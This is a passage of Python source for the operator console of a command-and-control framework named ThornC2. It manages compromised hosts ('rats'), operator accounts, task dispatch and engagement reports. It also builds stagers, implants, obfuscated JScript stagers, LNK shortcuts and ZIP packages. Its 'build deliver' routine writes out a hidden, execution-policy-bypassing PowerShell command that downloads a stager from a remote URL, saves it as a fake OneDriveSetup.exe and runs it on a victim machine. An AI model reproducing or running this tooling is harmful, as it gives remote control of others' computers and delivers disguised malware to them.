        info(f"API key (shown once): {bold(data['api_key'])}")
        info(f"Share with operator: config {url} {data['api_key']}")

    def do_grant(self, arg):
        """grant <username> <imp_id>  —  Give a user access to an implant ID"""
        parts = arg.split()
        if len(parts) != 2:
            err("Usage: grant <username> <imp_id>")
            return
        username, imp_id = parts
        s, url = self._session()
        if not s: return
        resp = check(s.post(f"{url}/api/users/{username}/implants", json={"imp_id": imp_id}))
        if not resp: return
        data = resp.json()
        if 'error' in data:
            err(data['error'])
            return
        ok(f"{cyan(username)} granted access to implant {cyan(imp_id)}")

    def do_revoke(self, arg):
        """revoke <username> <imp_id>  —  Remove a user's access to an implant ID"""
        parts = arg.split()
        if len(parts) != 2:
            err("Usage: revoke <username> <imp_id>")
            return
        username, imp_id = parts
        s, url = self._session()
        if not s: return
        resp = check(s.delete(f"{url}/api/users/{username}/implants/{imp_id}"))
        if not resp: return
        if resp.json().get('revoked'):
            ok(f"{cyan(username)} access to {cyan(imp_id)} revoked.")
        else:
            warn(f"No access entry found for {username} / {imp_id}")

    def do_userdel(self, arg):
        """userdel <username>  —  Delete an operator account"""
        username = arg.strip()
        if not username:
            err("Usage: userdel <username>")
            return
        s, url = self._session()
        if not s: return
        resp = check(s.delete(f"{url}/api/users/{username}"))
        if not resp: return
        if resp.json().get('deleted'):
            ok(f"Operator {cyan(username)} deleted.")
        else:
            warn(f"No operator found with username '{username}'")

    # ── help ──────────────────────────────────────────────────────────────────

    # Shown only when a rat is active
    _RAT_CMDS = ("Active Rat", [
        ("shell",                          "Drop into interactive shell"),
        ('command "<cmd>" [-w] [-t <s>]',  "Dispatch a single command"),
        ("run <#|id> [key=value ...]",     "Dispatch any module by # or ID"),
        ("sleep <ms>",                     "Update beacon sleep interval"),
        ("upload <local> <remote>",        "Push a file to the rat"),
        ("die",                            "Kill the implant"),
        ("tasks",                          "Task history"),
        ("output <task_id>",               "Show full task output"),
    ])

    # All command groups — used by both do_help and do_help_all
    _HELP_GROUPS = [
        ("rats", "Rats", [
            ("rats",                           "List all rats"),
            ("use <# | rat_id>",               "Set active rat context"),
            ("back",                           "Clear active rat context"),
            ("info",                           "Show active rat details"),
            ("kill [# | rat_id | all]",        "Send die to implant and delete rat record"),
        ]),
        ("resources", "Resources", [
            ("modules [search]",               "List available modules  (sets # index)"),
            ("implants [search]",              "List generated implants"),
            ("stagers [search]",               "List generated stagers"),
            ("stations [search]",              "List generated stations"),
            ("shellcode",                      "List shellcode files"),
        ]),
        ("build", "Build & Generate", [
            ("build",                          "Show build config + status"),
            ("build config",                   "Edit payload config (key/IV/URL/imp_id)"),
            ("build all",                      "Full pipeline: stager + implant + donut"),
            ("build stager",                   "Compile + patch stager only"),
            ("build implant",                  "Compile + patch + donut implant only"),
            ("build jscript",                  "Generate obfuscated JScript stager"),
            ("build lnk",                      "Generate LNK shortcut"),
            ("build zip",                      "Build everything, package into ZIP"),
            ("build deliver",                  "Push stager to active rat via PowerShell"),
            ("generate",                       "List available generators"),
            ("generate <language>",            "Assemble implant from component snippets"),
            ("generate station <language>",    "Assemble station from component snippets"),
        ]),
        ("logs", "Logs", [
            ("log [--imp <id>] [--rat <id>] [--limit <n>]", "Show activity log (newest first)"),
            ("report [--imp <id>] [filename]", "Export engagement report as markdown"),
        ]),
        ("users", "Users", [
            ("users",                          "List operators and their implant access"),
            ("useradd <username>",             "Create operator account and print API key"),
            ("userdel <username>",             "Delete an operator account"),
            ("grant <username> <imp_id>",      "Give a user access to an implant ID"),
            ("revoke <username> <imp_id>",     "Remove a user's access to an implant ID"),
        ]),
        ("system", "System", [
            ("config <url> <api_key>",         "Save connection settings"),
            ("reload",                         "Reload modules from disk"),
            ("help all",                       "Full command reference"),
            ("exit / quit",                    "Exit the console"),
        ]),
    ]

    def _print_group(self, title, cmds):
        print(f"  {bold(orange(title))}")
        for name, desc in cmds:
            print(f"    {pad(cyan(name), 38)}  {grey(desc)}")
        print()

    def do_help(self, arg):
        """help [section|all]  —  Show help (section: rats resources build logs users system)"""
        arg = arg.strip().lower()

        # 'help all' → full reference
        if arg == "all":
            print()
            if self.active_rat:
                self._print_group(*self._RAT_CMDS)
            for _, title, cmds in self._HELP_GROUPS:
                self._print_group(title, cmds)
            return

        # 'help <section>' → just that section
        if arg:
            match = next(((t, c) for k, t, c in self._HELP_GROUPS if k.startswith(arg)), None)
            if match:
                print()
                self._print_group(*match)
            else:
                err(f"Unknown section '{arg}'  —  sections: " +
                    "  ".join(k for k, _, _ in self._HELP_GROUPS))
            return

        # bare 'help' → show active rat commands first if in rat context, then sections
        print()
        if self.active_rat:
            self._print_group(*self._RAT_CMDS)
        sections = "  ·  ".join(cyan(k) for k, _, _ in self._HELP_GROUPS)
        print(f"  {bold(orange('Sections:'))}  {sections}")
        print()
        print(f"    {pad(cyan('help <section>'), 38)}  {grey('show commands for a section')}")
        print(f"    {pad(cyan('help all'), 38)}  {grey('full command reference')}")
        print()

    # ── build ─────────────────────────────────────────────────────────────────

    def _build_guard(self, require_cargo=False):
        if not HAS_BUILDER:
            err(f"Builder not available: {_bab_err_str}")
            err(f"Expected bab package at: {_BUILDER_DIR / 'bab'}")
            return False
        if require_cargo:
            import shutil, os
            cargo_bin = Path(os.environ.get("CARGO_HOME", Path.home() / ".cargo")) / "bin"
            if not shutil.which("cargo") and not (cargo_bin / "cargo").exists():
                err("cargo not found — Rust is not installed on this machine.")
                info("Build commands that compile (all, stager, implant) must run on the build machine.")
                info("Install Rust:  curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh")
                return False
        return True

    def _build_cfg(self):
        """Load build config, seeding station URL from active Thorn connection."""
        cfg = load_build_cfg()
        thorn_cfg = load_config()
        if thorn_cfg:
            default_station = _BUILD_DEFAULTS.get("station", "http://127.0.0.1")
            if cfg.get("station") in ("", default_station):
                cfg["station"] = thorn_cfg["url"].rstrip("/")
                cfg["url"]     = cfg["station"]
        return cfg

    def do_build(self, arg):
        """build [config|all|stager|implant|jscript|lnk|zip|deliver]  —  Payload builder"""
        if not self._build_guard(): return
        sub = arg.strip().split()[0].lower() if arg.strip() else ""
        dispatch = {
            "config":  self._do_build_config,
            "all":     self._do_build_all,
            "stager":  self._do_build_stager,
            "implant": self._do_build_implant,
            "jscript": self._do_build_jscript,
            "lnk":     self._do_build_lnk,
            "zip":     self._do_build_zip,
            "deliver": self._do_build_deliver,
        }
        if sub in dispatch:
            dispatch[sub]()
        else:
            self._do_build_status()

    def _do_build_status(self):
        cfg = self._build_cfg()
        show_build_cfg(cfg)
        subs = "config · all · stager · implant · jscript · lnk · zip · deliver"
        print(f"  {bold('Subcommands:')}  {grey(subs)}\n")

    def _do_build_config(self):
        cfg = self._build_cfg()
        thorn_cfg = load_config()
        if thorn_cfg and cfg.get("station") == thorn_cfg["url"].rstrip("/"):
            info(f"Station URL synced from Thorn connection: {cyan(cfg['station'])}")
        edit_build_cfg(cfg)

    def _do_build_all(self):
        if not self._build_guard(require_cargo=True): return
        build_all(self._build_cfg())

    def _do_build_stager(self):
        if not self._build_guard(require_cargo=True): return
        build_stager(self._build_cfg())

    def _do_build_implant(self):
        if not self._build_guard(require_cargo=True): return
        build_implant(self._build_cfg())

    def _do_build_jscript(self):
        jscript_stager(self._build_cfg())

    def _do_build_lnk(self):
        do_lnk(self._build_cfg())

    def _do_build_zip(self):
        cfg = self._build_cfg()
        build_all(cfg)
        embed_in_zip(cfg)

    def _do_build_deliver(self):
        """Download + execute stager on the active rat via PowerShell."""
        if not self._need_rat(): return
        cfg = self._build_cfg()
        stager_url = cfg.get("stager_url", "")
        if not stager_url or stager_url == _BUILD_DEFAULTS.get("stager_url"):
            err("Stager URL not configured — run: build config")
            return
        s, url = self._session()
        if not s: return
        module_id = self._find_shell_module(s, url)
        if not module_id: return
        ps = (
            f"$p='$env:TEMP\\OneDriveSetup.exe';"
            f"(New-Object Net.WebClient).DownloadFile('{stager_url}',$p);"
            f"Start-Process $p"
        )
        command = f'powershell -w hidden -ep bypass -c "{ps}"'
        info(f"Stager URL:  {cyan(stager_url)}")
        info(f"Target rat:  {cyan(self.active_rat[:32])}")
        task_id, _ = self._dispatch_task(s, url, module_id, {"command": command}, wait=False)
        if task_id:
            ok(f"Delivery task dispatched  {cyan(task_id)}")
            info(f"Run  {grey(f'output {task_id}')}  to verify execution")

    def complete_build(self, text, line, begidx, endidx):
        subs = ["config", "all", "stager", "implant", "jscript", "lnk", "zip", "deliver"]
        return [s for s in subs if s.startswith(text)]

    # ── log ───────────────────────────────────────────────────────────────────

    def do_log(self, arg):
        """log [--rat <id>] [--imp <imp_id>] [--limit <n>]  —  Show activity log (newest first)"""
        s, url = self._session()
        if not s: return
        parts  = arg.split()
        params: dict = {'limit': 50}
        i = 0
        while i < len(parts):
            if parts[i] == '--limit' and i + 1 < len(parts):
                params['limit'] = parts[i + 1]; i += 2
            elif parts[i] == '--rat' and i + 1 < len(parts):
                params['rat_id'] = parts[i + 1]; i += 2
            elif parts[i] == '--imp' and i + 1 < len(parts):
                params['imp_id'] = parts[i + 1]; i += 2
            else:
                i += 1
        resp = check(s.get(f"{url}/api/logs", params=params))
        if not resp: return
        entries = resp.json()
        if not entries:
            info("No log entries yet.")
            return
        _COLOR = {
            'RAT_NEW':       GREEN,
            'TASK_QUEUED':   CYAN,
            'TASK_COMPLETE': YELLOW,
            'RAT_KILLED':    RED,
        }
        imp_filter = params.get('imp_id', '')
        title_suffix = f"  {grey(f'imp={imp_filter}')}" if imp_filter else ''
        rows = []
        for e in reversed(entries):   # oldest → newest
            ev  = e.get('event', '?')
            col = _COLOR.get(ev, RESET)
            rows.append([
                grey(fmt_ts(e.get('ts'))),
                f"{col}{ev}{RESET}",
                e.get('msg', ''),
            ])
        table(rows, ["Timestamp", "Event", "Message"],
              title=f"Activity Log{title_suffix}  {grey(f'({len(entries)} entries)')}")

    # ── report ────────────────────────────────────────────────────────────────

    def do_report(self, arg):
        """report [--imp <imp_id>] [filename]  —  Export engagement report as markdown"""
        s, url = self._session()
        if not s: return

        # Parse --imp flag; remaining tokens become filename
        parts    = arg.split()
        imp_id   = None
        filtered = []
        i = 0
        while i < len(parts):
            if parts[i] == '--imp' and i + 1 < len(parts):
                imp_id = parts[i + 1]; i += 2
            else:
                filtered.append(parts[i]); i += 1
        leftover = ' '.join(filtered).strip()

        rats_resp = check(s.get(f"{url}/api/rats"))
        if not rats_resp: return
        rats = rats_resp.json()
        if imp_id:
            rats = [r for r in rats if r.get('imp_id') == imp_id]
        if not rats:
            warn("No rats to include in report.")
            return

        rat_tasks: dict = {}
        for rat in rats:
            t_resp = check(s.get(rat_url(url, rat['id'], 'tasks')))
            rat_tasks[rat['id']] = t_resp.json() if t_resp else []

        now      = datetime.now()
        filename = leftover or f"thorn_report_{now.strftime('%Y%m%d_%H%M%S')}.md"
        out_dir  = Path("reports")
        out_dir.mkdir(exist_ok=True)
        out_path = out_dir / filename

        def _ts(ts_ms):
            if not ts_ms: return '—'
            return datetime.fromtimestamp(ts_ms / 1000).strftime('%Y-%m-%d %H:%M:%S')

        md: list = []
        md.append("# ThornC2 Engagement Report")
        md.append("")
        md.append(f"**Generated:** {now.strftime('%Y-%m-%d %H:%M:%S')}")
        if imp_id:
            md.append(f"**Implant ID:** `{imp_id}`")
        md.append("")

        total     = sum(len(v) for v in rat_tasks.values())
        completed = sum(sum(1 for t in v if t.get('completed_at', 0)) for v in rat_tasks.values())
        md.append("## Summary")
        md.append("")
        md.append("| | |")
        md.append("|---|---|")
        md.append(f"| Hosts compromised | {len(rats)} |")
        md.append(f"| Tasks dispatched  | {total} |")
        md.append(f"| Tasks completed   | {completed} |")
        md.append("")
        md.append("---")
        md.append("")
        md.append("## Hosts")
        md.append("")

        for rat in sorted(rats, key=lambda r: r.get('first_seen', 0)):
            user   = rat.get('user',   '?')
            host   = rat.get('host',   '?')
            domain = rat.get('domain', '?')
            md.append(f"### {host}")
            md.append("")
            md.append("| | |")
            md.append("|---|---|")
            md.append(f"| User          | `{user}@{domain}` |")
            md.append(f"| First contact | {_ts(rat.get('first_seen'))} |")
            md.append(f"| Last seen     | {_ts(rat.get('last_seen'))} |")
            md.append(f"| Rat ID        | `{rat['id']}` |")
            md.append("")

            done = sorted(
                [t for t in rat_tasks[rat['id']] if t.get('completed_at', 0)],
                key=lambda t: t.get('scheduled_at', 0)
            )
            if done:
                md.append(f"#### Tasks ({len(done)} completed)")
                md.append("")
                for t in done:
                    display = t.get('display') or t.get('id', '?')
                    output  = (t.get('output') or '').strip()
                    md.append(f"**{_ts(t.get('scheduled_at'))}** — {display}")
                    md.append("")
                    if output:
                        md.append("```")
                        md.append(output[:3000])
                        md.append("```")
                        md.append("")
            else:
                md.append("*No completed tasks.*")
                md.append("")

            md.append("---")
            md.append("")

        out_path.write_text("\n".join(md))
        ok(f"Report written  →  {cyan(str(out_path))}")

    # ── exit / quit ───────────────────────────────────────────────────────────

    def do_exit(self, arg):
        """exit  —  Exit the console"""
        print(f"\n  {grey('bye')}\n")
        return True

    def do_quit(self, arg):
        """quit  —  Exit the console"""
        return self.do_exit(arg)

    def do_EOF(self, arg):
        print()
        return self.do_exit(arg)


# ── Entry point ───────────────────────────────────────────────────────────────

if __name__ == "__main__":
    try:
        ThornConsole().cmdloop()
    except KeyboardInterrupt:
        print(f"\n\n  {grey('interrupted')}\n")
        sys.exit(0)
